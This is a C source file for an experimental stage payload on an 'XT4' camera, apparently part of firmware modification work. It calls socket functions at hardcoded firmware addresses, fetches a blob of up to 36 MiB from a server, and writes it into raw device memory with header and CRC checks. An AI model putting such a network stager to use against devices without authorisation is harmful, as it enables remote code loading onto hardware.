/* SPDX-License-Identifier: GPL-2.0-only
 * Experimental Slot B receiver for an XT4R staging blob.
 *
 * NOT FOR DEPLOYMENT YET: this writes the received blob into the candidate
 * staging window 0x05000000..0x07400000.  A hardware L2 snapshot and proof that
 * the window is free of live kernel/DMA allocations are still required.
 *
 * Far-end protocol: camera sends XT4P {magic, 0, 0, version=1}; server replies
 * with {XT4T, blob_length, 0, version=1} followed by the XT4R blob.
 */
#include <stdint.h>

typedef uint32_t (*sock_socket_fn)(int, int, int);
typedef int (*sock_set_blocking_fn)(int, int);
typedef int (*sock_connect_fn)(int, const void *, int);
typedef int (*sock_get_err_fn)(int);
typedef int (*sock_close_fn)(int);

#define XT4_SOCK_SOCKET       ((sock_socket_fn)0x041B5DDCu)
#define XT4_SOCK_SET_BLOCKING ((sock_set_blocking_fn)0x041B2F8Cu)
#define XT4_SOCK_CONNECT      ((sock_connect_fn)0x041B3214u)
#define XT4_SOCK_GET_ERR      ((sock_get_err_fn)0x041B34E0u)
#define XT4_SOCK_CLOSE        ((sock_close_fn)0x041B3070u)
#define XT4_SOCK_WAIT         ((int (*)(int, int, uint32_t))0x0089E79Cu)
#define XT4_SOCK_SEND_ALL     ((int (*)(int, const void *, uint32_t))0x0089DD28u)
#define XT4_SOCK_RECV_ALL     ((int (*)(int, void *, uint32_t))0x0089DDD4u)
#define XT4_WLAN_HANDLE_ADDR  0x0394AD84u
#define XT4_GS_ADDR           0x044E0000u
#define STAGE_REQUEST_MAGIC   0x50345458u /* 'XT4P' */
#define STAGE_RESPONSE_MAGIC  0x54345458u /* 'XT4T' */
#define STAGE_DEST            0x05000000u
#define STAGE_MAX_BYTES       0x02400000u /* 36 MiB candidate window */

typedef struct {
    uint8_t len;
    uint8_t family;
    uint16_t port;
    uint32_t address;
    uint8_t zero[8];
} StageSockAddr;

static inline uint32_t rd32(uint32_t address) {
    return *(volatile const uint32_t *)(uintptr_t)address;
}

static inline uint16_t swap16(uint16_t value) {
    return (uint16_t)((value >> 8u) | (value << 8u));
}

static uint32_t crc32_update(uint32_t crc, const uint8_t *p, uint32_t len) {
    while (len-- != 0u) {
        crc ^= *p++;
        for (uint32_t i = 0u; i < 8u; ++i)
            crc = (crc >> 1) ^ (0xEDB88320u & (0u - (crc & 1u)));
    }
    return crc;
}

__attribute__((noinline)) uint32_t keyless_diag_payload(void) {
    if (rd32(XT4_WLAN_HANDLE_ADDR) == 0u) return 0xB00700E0u;
    uint32_t ip = rd32(XT4_GS_ADDR + 29u * 4u);
    uint32_t port = rd32(XT4_GS_ADDR + 30u * 4u);
    int fd = XT4_SOCK_SOCKET(2, 1, 0);
    if (fd < 0) return 0xB00700E1u;
    (void)XT4_SOCK_SET_BLOCKING(fd, 0);

    StageSockAddr sa;
    sa.len = 16u;
    sa.family = 2u;
    sa.port = swap16((uint16_t)port);
    sa.address = ip;
    for (uint32_t i = 0u; i < 8u; ++i) sa.zero[i] = 0u;
    int rc = XT4_SOCK_CONNECT(fd, &sa, 16);
    if (rc < 0) {
        int err = XT4_SOCK_GET_ERR(fd);
        if ((err != 235 && err != 236) || !XT4_SOCK_WAIT(fd, 1, 100u)) {
            (void)XT4_SOCK_CLOSE(fd);
            return 0xB00700E2u;
        }
    }

    volatile uint32_t req[4];
    req[0] = STAGE_REQUEST_MAGIC;
    req[1] = 0u;
    req[2] = 0u;
    req[3] = 1u;
    if (!XT4_SOCK_SEND_ALL(fd, (const void *)req, sizeof(req))) {
        (void)XT4_SOCK_CLOSE(fd);
        return 0xB00700E3u;
    }
    uint32_t rsp[4];
    if (!XT4_SOCK_RECV_ALL(fd, rsp, sizeof(rsp)) ||
        rsp[0] != STAGE_RESPONSE_MAGIC || rsp[3] != 1u ||
        rsp[1] < 64u || rsp[1] > STAGE_MAX_BYTES) {
        (void)XT4_SOCK_CLOSE(fd);
        return 0xB00700E4u;
    }
    uint32_t length = rsp[1];
    if (!XT4_SOCK_RECV_ALL(fd, (void *)(uintptr_t)STAGE_DEST, length)) {
        (void)XT4_SOCK_CLOSE(fd);
        return 0xB00700E5u;
    }
    (void)XT4_SOCK_CLOSE(fd);

    const volatile uint32_t *h = (const volatile uint32_t *)(uintptr_t)STAGE_DEST;
    if (h[0] != 0x52345458u || h[1] != 1u || h[3] != 4096u) return 0xB00700E6u;
    uint32_t bitmap_size = h[8];
    uint32_t payload_size = h[6];
    if (bitmap_size + payload_size + 64u != length) return 0xB00700E7u;
    uint32_t crc = crc32_update(0xFFFFFFFFu,
                                (const uint8_t *)(uintptr_t)(STAGE_DEST + 64u),
                                bitmap_size + payload_size);
    if (~crc != h[9]) return 0xB00700E8u;
    return 0xB00700EEu;
}
